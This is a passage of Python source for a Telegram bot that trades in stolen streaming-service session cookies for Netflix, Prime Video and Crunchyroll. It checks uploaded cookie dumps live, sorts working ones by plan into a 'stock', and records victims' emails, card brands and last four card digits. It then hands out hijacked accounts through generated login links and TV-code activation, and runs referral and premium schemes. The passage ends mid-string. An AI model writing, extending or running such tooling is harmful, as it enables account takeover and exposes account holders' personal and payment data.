                ck = {str(c.get("name")): str(c.get("value", "")) for c in arr}
                blob = build_cr_cookie_header(ck)
                if _cr_keys_present(blob):
                    return [{"raw": blob, "label": f"{source_name} json"}]
        except Exception:
            pass

    for pat in [r"\r?\n\s*\$\s*(?:\r?\n|$)", r"\r?\n\s*[-=~*]{3,}\s*(?:\r?\n|$)"]:
        if re.search(pat, text):
            blocks = [b.strip() for b in re.split(pat, text) if _cr_keys_present(b)]
            if blocks:
                return [{"raw": b, "label": f"{source_name} #{i+1}"} for i, b in enumerate(blocks)]

    if text.lower().count("netscape") > 1 or text.count("# Netscape") > 1:
        parts = [p.strip() for p in re.split(r"(?=# Netscape HTTP Cookie File)", text, flags=re.I) if p.strip()]
        raws = [p for p in parts if _cr_keys_present(p)]
        if raws:
            return [{"raw": p, "label": f"{source_name} #{i+1}"} for i, p in enumerate(raws)]

    lines, blocks, curr, seen = text.splitlines(), [], [], False
    for line in lines:
        if ("\tetp_rt\t" in line or "\tc_secure_login\t" in line or "\tc_secure_uid\t" in line) and seen:
            blocks.append("\n".join(curr).strip())
            curr = [line]
        else:
            if any(k in line for k in ("\tetp_rt", "\tc_secure_login", "\tc_secure_uid")):
                seen = True
            curr.append(line)
    if curr:
        blocks.append("\n".join(curr).strip())
    valid = [b for b in blocks if _cr_keys_present(b)]
    if len(valid) > 1:
        return [{"raw": b, "label": f"{source_name} #{i+1}"} for i, b in enumerate(valid)]

    chunks = [c.strip() for c in re.split(r"\n\s*\n+", text) if _cr_keys_present(c)]
    if len(chunks) > 1:
        return [{"raw": c, "label": f"{source_name} #{i+1}"} for i, c in enumerate(chunks)]

    if _cr_keys_present(text):
        return [{"raw": text, "label": f"{source_name} single"}]
    return []


def validate_cr_session(cookies_dict: dict) -> dict:
    if not cookies_dict:
        return {"valid": False, "error": "empty cookies"}
    has_auth = any(k in cookies_dict for k in ("etp_rt", "c_secure_login", "c_secure_uid", "session_id"))
    if not has_auth:
        return {"valid": False, "error": "missing auth cookies"}
    try:
        r = requests.get(
            f"{CR_API_BASE}/",
            headers={
                "User-Agent": CR_UA,
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.9",
                "Cookie": build_cr_cookie_header(cookies_dict),
            },
            allow_redirects=False, timeout=15, verify=False,
        )
        loc = r.headers.get("Location", "")
        if r.status_code in (301, 302, 303, 307, 308) and "/login" in loc.lower():
            return {"valid": False, "error": "session expired"}
        if r.status_code == 200:
            return {"valid": True}
        return {"valid": False, "error": f"http {r.status_code}"}
    except Exception as e:
        return {"valid": False, "error": str(e)[:120]}


def fetch_cr_subscription(cookies_dict: dict) -> dict:
    info = {
        "valid": False, "plan": "Crunchyroll",
        "country": "US",
        "account_name": None, "email": None,
        "payment_method": None, "subscription_id": None,
        "user_id": None, "is_subscribed": False,
    }
    headers = {
        "User-Agent": CR_UA,
        "Accept": "application/json,text/html",
        "Accept-Language": "en-US,en;q=0.9",
        "Cookie": build_cr_cookie_header(cookies_dict),
    }
    try:
        r = requests.get(f"{CR_API_BASE}/", headers=headers, allow_redirects=True, timeout=15, verify=False)
        t = r.text or ""
        if r.status_code == 200 and ("crunchyroll.com" in (r.url or "").lower()):
            info["valid"] = True
            m = re.search(r'"membership":\s*\{[^}]*"name":\s*"([^"]+)"', t)
            if m:
                info["plan"] = m.group(1)
            for p in ("Mega Fan", "Ultimate Fan", "Fan", "Mega", "Ultimate"):
                if p.lower() in t.lower():
                    info["plan"] = p
                    break
            em = re.search(r'"email":\s*"([^"]+)"', t)
            if em:
                info["email"] = em.group(1)
            nm = re.search(r'"username":\s*"([^"]+)"', t)
            if nm:
                info["account_name"] = nm.group(1)
            sub = re.search(r'"subscription_id":\s*"?([A-Za-z0-9_-]+)"?', t)
            if sub:
                info["subscription_id"] = sub.group(1)
            info["is_subscribed"] = bool(info["subscription_id"] or "premium" in t.lower() or info["plan"] != "Crunchyroll")
        else:
            info["valid"] = True
    except Exception:
        pass
    return info


def activate_cr_tv_code(cookies_dict: dict, code: str) -> dict:
    code_clean = re.sub(r"[^A-Za-z0-9]", "", code or "").upper()
    out = {
        "ok": False, "message": "", "code": code_clean,
        "device": "Smart TV", "plan": "", "plan_key": "other",
    }
    if len(code_clean) < 6 or len(code_clean) > 10:
        out["message"] = "invalid code — send the TV code shown on Crunchyroll"
        return out

    if not cookies_dict:
        out["message"] = "cookie missing auth"
        return out

    s = requests.Session()
    s.verify = False
    s.trust_env = False
    for k, v in cookies_dict.items():
        try:
            s.cookies.set(k, v, domain=".crunchyroll.com", path="/")
            s.cookies.set(k, v, domain=".crunchyroll.com", path="/v2")
            s.cookies.set(k, v, domain=".crunchyroll.com", path="/activate")
        except Exception:
            pass

    hdrs = {
        "User-Agent": CR_UA,
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Origin": "https://activate.crunchyroll.com",
        "Referer": f"{CR_ACTIVATE_URL}/",
    }

    # Try the activation page first
    try:
        r = s.get(f"{CR_ACTIVATE_URL}/", headers=hdrs, timeout=20, allow_redirects=True)
        page = r.text or ""
    except Exception as e:
        out["message"] = f"activate page failed: {str(e)[:80]}"
        return out

    # Extract CSRF / JWT if present
    csrf = ""
    for p in [
        r'name="csrf_token"\s+value="([^"]+)"',
        r'"csrfToken"\s*:\s*"([^"]+)"',
        r'csrf_token["\']?\s*[:=]\s*["\']([^"\']+)',
    ]:
        m = re.search(p, page)
        if m:
            csrf = m.group(1)
            break

    # Device name from page
    dev = "Smart TV"
    dm = re.search(r'"device_name"\s*:\s*"([^"]+)"', page)
    if dm:
        dev = strip_surrogates(dm.group(1)) or "Smart TV"

    # Multiple endpoint formats — Crunchyroll uses HTML form or JSON
    payload_form = {
        "code": code_clean,
        "activation_code": code_clean,
        "csrf_token": csrf,
        "flow": "tv_activation",
    }
    payload_json = {
        "code": code_clean,
        "activationCode": code_clean,
        "deviceName": "Smart TV",
    }

    attempts = [
        ("POST", f"{CR_ACTIVATE_URL}/", payload_form, hdrs),
        ("POST", f"{CR_ACTIVATE_URL}/activate", payload_form, hdrs),
        ("POST", f"{CR_API_BASE}/activate", payload_form, hdrs),
        ("POST", f"{CR_API_BASE}/v2/activate", payload_json,
         {**hdrs, "Content-Type": "application/json", "Accept": "application/json"}),
        ("POST", f"{CR_API_BASE}/auth/activate", payload_json,
         {**hdrs, "Content-Type": "application/json", "Accept": "application/json"}),
    ]

    last_err = ""
    for method, url, payload, h in attempts:
        try:
            if isinstance(payload, dict) and "Content-Type" in h and "json" in h["Content-Type"]:
                resp = s.request(method, url, json=payload, headers=h, timeout=25, allow_redirects=True)
            else:
                resp = s.request(method, url, data=payload, headers=h, timeout=25, allow_redirects=True)
            body = resp.text or ""
            low = body.lower()
            final = (resp.url or "").lower()

            if any(x in low for x in ("success", "activated", "device activated", "logged in")) and not any(
                    x in low for x in ("invalid code", "expired", "error")):
                out["ok"] = True
                out["message"] = "crunchyroll tv activated"
                out["device"] = dev
                info = fetch_cr_subscription(cookies_dict)
                out["plan"] = info.get("plan") or "Crunchyroll"
                out["plan_key"] = normalize_plan(out["plan"])
                return out

            if "invalid" in low or "incorrect" in low or "expired" in low:
                out["message"] = "code invalid or expired — get a fresh code"
                return out

            if any(x in final for x in ("/browse", "/home", "/dashboard", "/welcome")):
                out["ok"] = True
                out["message"] = "crunchyroll tv activated"
                out["device"] = dev
                info = fetch_cr_subscription(cookies_dict)
                out["plan"] = info.get("plan") or "Crunchyroll"
                out["plan_key"] = normalize_plan(out["plan"])
                return out

            last_err = f"{resp.status_code} {url}"
        except Exception as e:
            last_err = f"{str(e)[:80]}"

    out["message"] = f"crunchyroll activation failed: {last_err or 'unknown'}"
    return out


def take_cr_from_store() -> Optional[dict]:
    store = load_cr_store()
    if not store:
        return None
    dead = []
    winner = None
    for i, entry in enumerate(store[:20]):
        raw = entry.get("raw") or ""
        ck = parse_cr_cookies(raw)
        if not ck:
            dead.append(i)
            continue
        v = validate_cr_session(ck)
        if not v.get("valid"):
            dead.append(i)
            continue
        info = fetch_cr_subscription(ck)
        winner = {"entry": entry, "cookies": ck, "info": info}
        break
    if dead:
        new_store = [e for i, e in enumerate(store) if i not in dead]
        save_cr_store(new_store)
    return winner


# ═══════════════════ STORE (Netflix) ═══════════════════
def store_add_working(results: List[dict]) -> dict:
    store = load_store()
    seen = set()
    for plan_list in store.values():
        for e in plan_list:
            if e.get("fp"):
                seen.add(e["fp"])
    counts = {"premium": 0, "standard": 0, "basic": 0, "mobile": 0, "other": 0}
    added = 0
    for h in results:
        if h.get("status") != "working":
            continue
        fp = cookie_fingerprint(h["cookies"])
        if fp and fp in seen:
            continue
        if fp:
            seen.add(fp)
        key = h.get("plan_key") or normalize_plan(h.get("plan", ""))
        if key not in store:
            key = "other"
        entry = {
            "id": fp[:16] if fp else hashlib.md5(str(time.time()).encode()).hexdigest()[:16],
            "fp": fp,
            "plan": key,
            "plan_name": h.get("plan"),
            "email": strip_surrogates(h.get("email") or ""),
            "country": h.get("country"),
            "extra": h.get("extra_members"),
            "price": h.get("price"),
            "pay_type": h.get("pay_type"),
            "card_brand": h.get("card_brand"),
            "card_last4": h.get("card_last4"),
            "next_billing": h.get("next_billing"),
            "video_quality": h.get("video_quality"),
            "max_streams": h.get("max_streams"),
            "cookie_header": strip_surrogates(cookies_to_header(h["cookies"])),
            "cookies": h["cookies"],
            "added": utc_iso_z(),
            "used": 0,
        }
        store[key].append(entry)
        counts[key] = counts.get(key, 0) + 1
        added += 1
    save_store(store)
    counts["total"] = added
    return counts


def store_stats() -> str:
    store = load_store()
    lines = ["<blockquote>📦 <b>Netflix Stock</b>"]
    total = 0
    for k in ("premium", "standard", "basic", "mobile", "other"):
        n = len(store.get(k, []))
        total += n
        lines.append(f"├ {PLAN_ICON.get(k, '🔹')} {k.title()} <code>{n}</code>")
    lines.append(f"└ Total <code>{total}</code></blockquote>")
    return "\n".join(lines)


def prime_stats() -> str:
    try:
        n = len(load_prime_store())
    except Exception:
        n = 0
    return f"<blockquote>📦 <b>Prime Stock</b>\n└ Cookies <code>{n}</code></blockquote>"


def cr_stats() -> str:
    try:
        n = len(load_cr_store())
    except Exception:
        n = 0
    return f"<blockquote>📦 <b>Crunchyroll Stock</b>\n└ Cookies <code>{n}</code></blockquote>"


def take_from_store(plan_key: str, need_token: bool = True) -> Optional[dict]:
    store = load_store()
    bucket = list(store.get(plan_key, []))
    if not bucket:
        return None
    bucket.sort(key=lambda e: (int(e.get("used") or 0), e.get("added") or ""))
    dead = []
    winner = None
    for entry in bucket[:15]:
        cookies = entry.get("cookies")
        if not cookies:
            hdr = entry.get("cookie_header", "")
            cookies = parse_cookie_file(hdr.encode("utf-8", errors="ignore"), "store") or []
        res = check_one_cookie(cookies, entry.get("email") or "store", need_token=False)
        if res["status"] != "working":
            dead.append(entry["id"])
            continue
        real = res.get("plan_key") or plan_key
        if real != plan_key and real in store:
            entry2 = dict(entry)
            entry2["plan"] = real
            entry2["plan_name"] = res.get("plan")
            entry2["email"] = res.get("email")
            store[plan_key] = [e for e in store[plan_key] if e.get("id") != entry["id"]]
            store.setdefault(real, []).append(entry2)
            save_store(store)
            continue
        if need_token:
            jar = cookies_to_dict(cookies)
            nid = jar.get("NetflixId") or res.get("netflix_id")
            sec = jar.get("SecureNetflixId")
            tok = None
            for _ in range(3):
                tok = generate_nftoken(nid, secure_id=sec, extra_cookies=jar)
                if tok:
                    break
                time.sleep(0.5)
            if tok:
                links = build_nftoken_links(tok)
                res["token"] = tok
                res["login_pc"] = links["pc"]
                res["login_mobile"] = links["mobile"]
                res["login_mobile_web"] = links.get("mobile_web") or links["mobile"]
                res["login_tv"] = links["tv"]
            res["netflix_id"] = nid
        winner = (entry, res)
        break
    if dead:
        store = load_store()
        store[plan_key] = [e for e in store.get(plan_key, []) if e.get("id") not in dead]
        save_store(store)
    if not winner:
        return None
    entry, res = winner
    store = load_store()
    for i, e in enumerate(store.get(plan_key, [])):
        if e.get("id") == entry["id"]:
            store[plan_key][i]["used"] = int(e.get("used") or 0) + 1
            store[plan_key][i]["email"] = res.get("email") or e.get("email")
            break
    save_store(store)
    return {"entry": entry, "check": res}


# ═══════════════════ UI ═══════════════════
def main_menu_inline(uid: int):
    rows = [
        [ibtn("🔎 Check", "menu:check", style="primary"),
         ibtn("✨ Purify", "menu:purify", style="primary")],
        [ibtn("✂️ Split", "menu:split", style="primary"),
         ibtn("🎬 TV Login", "menu:tvlogin", style="primary")],
        [ibtn("📍 Get Basic", "menu:get:basic", style="success"),
         ibtn("📍 Get Standard", "menu:get:standard", style="success")],
        [ibtn("📍 Get Premium", "menu:get:premium", style="success"),
         ibtn("📊 My Stats", "menu:stats", style="primary")],
        [ibtn("📺 Prime TV", "menu:primetv", style="primary"),
         ibtn("🍥 Crunchyroll TV", "menu:crtv", style="primary")],
        [ibtn("⭐ Premium", "menu:premium", style="primary"),
         ibtn("🔗 Referral", "menu:referral", style="primary")],
        [ibtn("🎁 Claim Referral", "menu:claim", style="success"),
         ibtn("··· Help", "menu:help", style="primary")],
        [ibtn("💬 Dev", url=DEV_LINK, style="primary")],
    ]
    if is_admin(uid):
        rows.append([ibtn("🛠 Admin Panel", "menu:admin", style="primary")])
    return {"inline_keyboard": rows}


def main_menu_kb(uid: int):
    return main_menu_inline(uid)


def admin_menu_inline():
    return kb([
        [ibtn("📤 Upload Netflix", "adm:upload_nf", style="primary"),
         ibtn("📊 Netflix Stats", "adm:stats_nf", style="primary")],
        [ibtn("📤 Upload Prime", "adm:upload_prime", style="primary"),
         ibtn("📊 Prime Stats", "adm:stats_prime", style="primary")],
        [ibtn("📤 Upload Crunchyroll", "adm:upload_cr", style="primary"),
         ibtn("📊 Crunchyroll Stats", "adm:stats_cr", style="primary")],
        [ibtn("📣 Broadcast", "adm:broadcast", style="primary")],
        [ibtn("🧹 Clear Netflix", "adm:clear_nf", style="danger"),
         ibtn("🧹 Clear Prime", "adm:clear_prime", style="danger")],
        [ibtn("🧹 Clear Crunchyroll", "adm:clear_cr", style="danger"),
         ibtn("◀️ Main Menu", "menu:main", style="primary")],
    ])


def admin_menu_kb():
    return admin_menu_inline()


def plan_inline(prefix: str):
    return kb([
        [ibtn("👑  PREMIUM  ·  4K + HDR", f"{prefix}:premium", style="primary")],
        [ibtn("⭐  STANDARD  ·  1080p", f"{prefix}:standard", style="primary")],
        [ibtn("📺  BASIC  ·  720p", f"{prefix}:basic", style="primary")],
        [ibtn("📱  MOBILE  ·  480p", f"{prefix}:mobile", style="primary")],
        [ibtn("❌  Cancel", "cancel_action", style="danger")],
    ])


def nf_status_card(user_id: int) -> str:
    store = load_store()
    b, s, p = len(store.get("basic", [])), len(store.get("standard", [])), len(store.get("premium", []))
    try:
        prime_count = len(load_prime_store())
    except Exception:
        prime_count = 0
    try:
        cr_count = len(load_cr_store())
    except Exception:
        cr_count = 0
    prof = get_profile(user_id)
    checks = "∞" if (is_admin(user_id) or prof.get("premium")) else str(prof.get("checks", 0))
    prem = "✅" if prof.get("premium") else "❌"
    return (
        "🎬 <b>NF BOT</b> 🎬\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "<blockquote>📦 <b>Status</b>\n"
        f"├ Basic: <b>{b}</b>\n"
        f"├ Standard: <b>{s}</b>\n"
        f"├ Premium: <b>{p}</b>\n"
        f"├ Prime: <b>{prime_count}</b>\n"
        f"├ Crunchyroll: <b>{cr_count}</b>\n"
        f"├ Checks: <b>{checks}</b>\n"
        f"├ Premium: <b>{prem}</b>\n"
        f"├ Pending refs: <b>{prof.get('pending_refs', 0)}</b>\n"
        f"└ Referrals: <b>{prof.get('referrals', 0)}</b></blockquote>"
    )


def format_account_card(res: dict) -> str:
    extra = "✅ Yes" if res.get("extra_members") else "❌ No"
    pay = res.get("pay_type") or res.get("card_brand") or "—"
    if res.get("card_last4"):
        pay = f"{pay} ····{res.get('card_last4')}"
    icon = _plan_icon(res.get("plan") or "")
    return (
        "✅ <b>ACCOUNT READY</b>\n\n"
        "<blockquote>"
        f"📧 <b>Email</b>  <code>{strip_surrogates(res.get('email') or '—')}</code>\n"
        f"{icon} <b>Plan</b>  <b>{res.get('plan') or '—'}</b>\n"
        f"🌍 <b>Country</b>  <code>{res.get('country') or '—'}</code>\n"
        f"👤 <b>Name</b>  {strip_surrogates(res.get('name') or '—')}\n"
        f"💰 <b>Price</b>  {res.get('price') or '—'}\n"
        f"💳 <b>Payment</b>  {pay}\n"
        f"🎞 <b>Quality</b>  {res.get('video_quality') or '—'}  ·  🖥 <b>Streams</b> {res.get('max_streams') or '—'}\n"
        f"📅 <b>Next Bill</b>  {res.get('next_billing') or '—'}\n"
        f"➕ <b>Extra Members</b>  {extra}"
        "</blockquote>\n\n"
        "<blockquote>⚡ Tap the buttons below · Links expire in ~2 hours</blockquote>"
    )


def format_tv_success(tv: dict) -> str:
    plan_cn = plan_label_cn(tv.get("plan_key") or "", tv.get("plan") or "")
    device = tv.get("device") or "Smart TV"
    if not device.endswith("."):
        device += "."
    mins = max(1, TV_PROOF_TIMEOUT_SEC // 60)
    return (
        "✅ <b>TV activated!</b>\n"
        f"📺 <b>Code:</b> <code>{tv.get('code')}</code>\n"
        f"📦 {plan_cn}\n"
        f"📱 <b>Device:</b> {device}\n"
        f"📸 Send a screenshot within {mins} min or you'll be auto-banned."
    )


def format_cr_tv_success(cr: dict) -> str:
    device = cr.get("device") or "Smart TV"
    if not device.endswith("."):
        device += "."
    mins = max(1, TV_PROOF_TIMEOUT_SEC // 60)
    plan = cr.get("plan") or "Crunchyroll"
    return (
        "✅ <b>Crunchyroll TV activated!</b>\n"
        f"📺 <b>Code:</b> <code>{cr.get('code')}</code>\n"
        f"📦 {plan}\n"
        f"📱 <b>Device:</b> {device}\n"
        f"📸 Send a screenshot within {mins} min or you'll be auto-banned."
    )


def progress_bar(done, total, width=12):
    if total <= 0:
        return "░" * width
    filled = min(int(width * done / total), width)
    return "█" * filled + "░" * (width - filled)


def format_progress(done, total, working, expired, errors, current, elapsed):
    bar = progress_bar(done, total)
    pct = int(100 * done / total) if total else 0
    speed = done / elapsed if elapsed > 0.5 else 0
    eta = int((total - done) / speed) if speed > 0 else 0
    speed_str = f"{speed:.1f}/s" if speed > 0 else "—"
    return (
        "⚡ <b>CHECKING COOKIES</b>\n\n"
        f"<code>[{bar}] {pct}%</code>\n\n"
        "<blockquote>"
        f"📦 Total: <b>{total}</b>   ✅ Hits: <b>{working}</b>\n"
        f"❌ Dead: <b>{expired}</b>   ⚠️ Error: <b>{errors}</b>"
        "</blockquote>\n"
        "<blockquote>"
        f"⏱ Elapsed: <b>{int(elapsed)}s</b>  ·  ETA: <b>{eta}s</b>  ·  Speed: <b>{speed_str}</b>"
        "</blockquote>\n"
        f"<i>🔎 {(current or '—')[:60]}</i>"
    )


def load_cookies_from_upload(file_bytes, filename):
    items = []
    if filename.lower().endswith(".zip"):
        try:
            with zipfile.ZipFile(io.BytesIO(file_bytes)) as zf:
                for info in zf.infolist():
                    if info.is_dir():
                        continue
                    base = os.path.basename(info.filename)
                    if not base or base.startswith("."):
                        continue
                    low = base.lower()
                    if not (low.endswith((".txt", ".json", ".cookies", ".log")) or "cookie" in low):
                        if info.file_size > 2_000_000:
                            continue
                    try:
                        raw = zf.read(info)
                        text_u = raw.decode("utf-8", errors="replace")
                        if text_u.count("NetflixId") > 1 and "\t" in text_u:
                            blocks = re.split(r"\n\s*\n+", text_u)
                            n = 0
                            for i, block in enumerate(blocks):
                                if "NetflixId" not in block and "SecureNetflixId" not in block:
                                    continue
                                cc = netscape_to_list(block) or parse_cookie_file(block.encode("utf-8", errors="ignore"), f"{base}#{i}")
                                if cc:
                                    n += 1
                                    items.append((f"{base}#{n}", cc))
                            if n:
                                continue
                        c = parse_cookie_file(raw, base)
                        if c:
                            items.append((base, c))
                    except Exception:
                        pass
        except Exception:
            pass
        return items

    try:
        text_u = file_bytes.decode("utf-8", errors="replace")
    except Exception:
        return items
    if text_u.count("NetflixId") > 1:
        blocks = re.split(r"\n\s*\n+", text_u)
        for i, block in enumerate(blocks):
            if "NetflixId" not in block and "SecureNetflixId" not in block:
                continue
            cc = netscape_to_list(block) if "\t" in block else parse_cookie_file(block.encode("utf-8", errors="ignore"), f"{filename}#{i}")
            if not cc:
                cc = parse_cookie_file(block.encode("utf-8", errors="ignore"), f"{filename}#{i}")
            if cc:
                items.append((f"{filename}#{i+1}", cc))
        if items:
            return items
    c = parse_cookie_file(file_bytes, filename)
    if c:
        items.append((filename, c))
    return items


# ═══════════════════ UI GATE ═══════════════════
def user_gate(chat_id: int, uid: int, username: str = "", full_name: str = "") -> bool:
    track_user(uid, username, full_name)
    banned, why = is_banned(uid)
    if banned:
        send_message(chat_id, f"⛔ <b>You are banned</b>\n<blockquote>{why}</blockquote>")
        return False
    missing = check_force_join(uid)
    if missing:
        send_message(
            chat_id,
            "🔒 <b>Join required channels</b>\n"
            "<blockquote>Join all channels, then tap ✅ I Joined.</blockquote>",
            reply_markup=join_gate_kb(),
        )
        return False
    return True


# ═══════════════════ HANDLERS ═══════════════════
def handle_start(chat_id, user_id, referrer_uid: int = None):
    if referrer_uid and referrer_uid != user_id:
        process_referral(user_id, referrer_uid)
    dismiss_reply_kb(chat_id)
    send_start_card(chat_id, nf_status_card(user_id), reply_markup=main_menu_inline(user_id))


def handle_help(chat_id, user_id):
    send_message(
        chat_id,
        "❓ <b>HELP</b>\n\n"
        "<blockquote>"
        "🔑 <b>Check</b> — send ZIP/TXT cookies · bot checks live · shows hits by plan\n\n"
        "✨ <b>Purify</b> — filter your cookie file, keep only working hits\n\n"
        "✂️ <b>Split</b> — split a large cookie file by plan into separate TXTs\n\n"
        "📺 <b>TV Login</b> — open netflix.com/tv2 on TV → send code here → auto-activate\n\n"
        "📺 <b>Prime TV</b> — open Prime Video on TV → send 6-char code → auto-pair\n\n"
        "🍥 <b>Crunchyroll TV</b> — open Crunchyroll on TV → send code → auto-activate\n\n"
        "🟢 <b>Get Basic/Standard/Premium</b> — bot grabs a working account from stock\n\n"
        "⭐ <b>Premium</b> — upgrade for unlimited checks\n\n"
        "🔗 <b>Referral</b> — get your invite link · earn checks per referral\n\n"
        f"🎁 <b>Claim Referral</b> — convert pending refs to checks (+{REFERRAL_CHECKS} each)"
        "</blockquote>\n\n"
        f"<i>Default checks: {DEFAULT_CHECKS} · Per referral: +{REFERRAL_CHECKS}</i>",
        reply_markup=main_menu_inline(user_id),
    )


def handle_my_stats(chat_id, user_id):
    prof = get_profile(user_id)
    store = load_store()
    b, s, p = len(store.get("basic", [])), len(store.get("standard", [])), len(store.get("premium", []))
    try:
        prime_count = len(load_prime_store())
    except Exception:
        prime_count = 0
    try:
        cr_count = len(load_cr_store())
    except Exception:
        cr_count = 0
    checks = "∞" if (is_admin(user_id) or prof.get("premium")) else str(prof.get("checks", 0))
    prem = "✅" if prof.get("premium") else "❌"
    joined = (prof.get("joined") or "")[:10]
    send_message(
        chat_id,
        "📊 <b>MY STATS</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "<blockquote>"
        "📦 <b>Status</b>\n"
        f"├ Basic: {b}\n"
        f"├ Standard: {s}\n"
        f"├ Premium: {p}\n"
        f"├ Prime: {prime_count}\n"
        f"├ Crunchyroll: {cr_count}\n"
        f"├ Checks: {checks}\n"
        f"├ Premium: {prem}\n"
        f"├ Pending refs: {prof.get('pending_refs', 0)}\n"
        f"├ Referrals: {prof.get('referrals', 0)}\n"
        f"└ Joined: {joined or '—'}"
        "</blockquote>",
        reply_markup=main_menu_inline(user_id),
    )


def handle_my_limit(chat_id, user_id):
    handle_my_stats(chat_id, user_id)


def handle_live_hits(chat_id, user_id):
    with hits_lock:
        hits = live_hits.get(user_id, [])
    if not hits:
        send_message(chat_id, "🔥 <b>LIVE HITS</b>\n<blockquote>No hits yet — send a cookie file first.</blockquote>")
        return
    lines = [f"🔥 <b>LIVE HITS</b> — <code>{len(hits)}</code> total\n<blockquote>━━━━━━━━━━━━━━━━━━━━</blockquote>"]
    for h in hits[-25:]:
        icon = _plan_icon(h.get("plan") or "")
        extra = " ➕" if h.get("extra_members") else ""
        lines.append(f"{icon} <code>[{h.get('country','??')}]</code> {strip_surrogates(h.get('email') or '?')} — <b>{h.get('plan','?')}</b>{extra}")
    send_message(chat_id, "\n".join(lines), reply_markup=main_menu_inline(user_id))


def handle_check_start(chat_id, user_id):
    with state_lock:
        pending_state[user_id] = {"mode": "check"}
    send_message(
        chat_id,
        "🔎 <b>CHECK</b>\n\n"
        "<blockquote>Send a ZIP or TXT cookie file.\n"
        "Bot checks every cookie live and returns hits by plan.</blockquote>",
        reply_markup=kb([[ibtn("❌ Cancel", "cancel_action", style="danger")]]),
    )


def handle_purify_start(chat_id, user_id):
    with state_lock:
        pending_state[user_id] = {"mode": "purify"}
    send_message(
        chat_id,
        "✨ <b>PURIFY</b>\n\n"
        "<blockquote>Send a ZIP or TXT cookie file.\n"
        "Bot checks every cookie live and returns only working hits.</blockquote>",
        reply_markup=kb([[ibtn("❌ Cancel", "cancel_action", style="danger")]]),
    )


def handle_split_start(chat_id, user_id):
    with state_lock:
        pending_state[user_id] = {"mode": "split"}
    send_message(
        chat_id,
        "✂️ <b>SPLIT</b>\n\n"
        "<blockquote>Send a ZIP or TXT cookie file.\n"
        "Bot checks each cookie and splits by plan:\n"
        "basic · standard · premium · mobile.</blockquote>",
        reply_markup=kb([[ibtn("❌ Cancel", "cancel_action", style="danger")]]),
    )


def handle_referral(chat_id, user_id):
    global BOT_USERNAME
    prof = get_profile(user_id)
    if not BOT_USERNAME:
        j = api("getMe", {})
        if j.get("ok"):
            BOT_USERNAME = j["result"].get("username", "")
    uname = str(BOT_USERNAME or "").lstrip("@")
    link = f"https://t.me/{uname}?start=ref{user_id}" if uname else "—"
    send_message(
        chat_id,
        "🔗 <b>REFERRAL</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"<blockquote>Your invite link:\n<code>{link}</code></blockquote>\n"
        "<blockquote>"
        f"📨 Pending refs: <b>{prof.get('pending_refs', 0)}</b>\n"
        f"✅ Total refs: <b>{prof.get('referrals', 0)}</b>\n"
        f"🔑 Checks balance: <b>{prof.get('checks', 0)}</b>"
        "</blockquote>\n\n"
        f"<i>Each referral = +{REFERRAL_CHECKS} checks · use 🎁 Claim Referral.</i>",
        reply_markup=main_menu_inline(user_id),
    )


def handle_claim_referral(chat_id, user_id):
    added = claim_referral_rewards(user_id)
    if added == 0:
        send_message(
            chat_id,
            "🎁 <b>CLAIM REFERRAL</b>\n"
            "<blockquote>No pending referrals to claim right now.\nShare your invite link to earn checks!</blockquote>",
            reply_markup=main_menu_inline(user_id),
        )
        return
    prof = get_profile(user_id)
    send_message(
        chat_id,
        "🎁 <b>REFERRAL CLAIMED!</b>\n\n"
        "<blockquote>"
        f"✅ Added: <b>+{added}</b> checks\n"
        f"🔑 New balance: <b>{prof.get('checks', 0)}</b> checks"
        "</blockquote>",
        reply_markup=main_menu_inline(user_id),
    )


def handle_premium_info(chat_id, user_id):
    prof = get_profile(user_id)
    current = "✅ Active" if prof.get("premium") else "❌ Not active"
    send_message(
        chat_id,
        "⭐ <b>PREMIUM</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "<blockquote>"
        f"Status: <b>{current}</b>\n\n"
        "Premium gives you:\n"
        "• Unlimited checks (∞)\n"
        "• Priority stock access\n"
        f"• {PREMIUM_CHECKS} checks on upgrade"
        "</blockquote>\n\n"
        "<i>Contact the developer to get Premium.</i>",
        reply_markup=kb([[ibtn("👨‍💻 Contact Dev", url=DEV_LINK, style="primary")]]),
    )


def handle_dev(chat_id, user_id):
    send_message(
        chat_id,
        "👨‍💻 <b>DEVELOPER</b>\n"
        "<blockquote>@uifoe — Premium · support · custom orders.</blockquote>",
        reply_markup=kb([[ibtn("👨‍💻 Open Dev", url=DEV_LINK, style="primary")]]),
    )


def handle_get_login_start(chat_id, user_id):
    used = user_daily_count(user_id)
    if used >= DAILY_LINK_LIMIT and not is_admin(user_id):
        send_message(
            chat_id,
            f"🚫 <b>DAILY LIMIT REACHED</b>\n"
            f"<blockquote>You've used all <b>{DAILY_LINK_LIMIT}</b> login slots for today\nCome back tomorrow ⏳</blockquote>",
            reply_markup=main_menu_inline(user_id),
        )
        return
    remaining = DAILY_LINK_LIMIT - used
    send_message(
        chat_id,
        f"🔗 <b>GET LOGIN</b>\n"
        f"<blockquote>⚡ Used today: <b>{used}</b> / <b>{DAILY_LINK_LIMIT}</b> · Remaining: <b>{remaining}</b></blockquote>\n"
        "💎 <b>Choose your plan below:</b>",
        reply_markup=plan_inline("login"),
    )


def handle_get_plan_direct(chat_id, user_id, plan_key: str, username: str = ""):
    used = user_daily_count(user_id)
    if used >= DAILY_LINK_LIMIT and not is_admin(user_id):
        send_message(
            chat_id,
            f"🚫 <b>DAILY LIMIT REACHED</b>\n"
            f"<blockquote>You've used all <b>{DAILY_LINK_LIMIT}</b> login slots for today\nCome back tomorrow ⏳</blockquote>",
            reply_markup=main_menu_inline(user_id),
        )
        return
    deliver_login(chat_id, user_id, plan_key, username=username)


def handle_tv_login_start(chat_id, user_id):
    used = user_daily_count(user_id)
    if used >= DAILY_LINK_LIMIT and not is_admin(user_id):
        send_message(
            chat_id,
            f"🚫 <b>DAILY LIMIT REACHED</b>\n"
            f"<blockquote>You've used all <b>{DAILY_LINK_LIMIT}</b> login slots for today\nCome back tomorrow ⏳</blockquote>",
            reply_markup=main_menu_inline(user_id),
        )
        return
    send_message(
        chat_id,
        "📺 <b>NETFLIX TV LOGIN</b>\n\n"
        "<blockquote>"
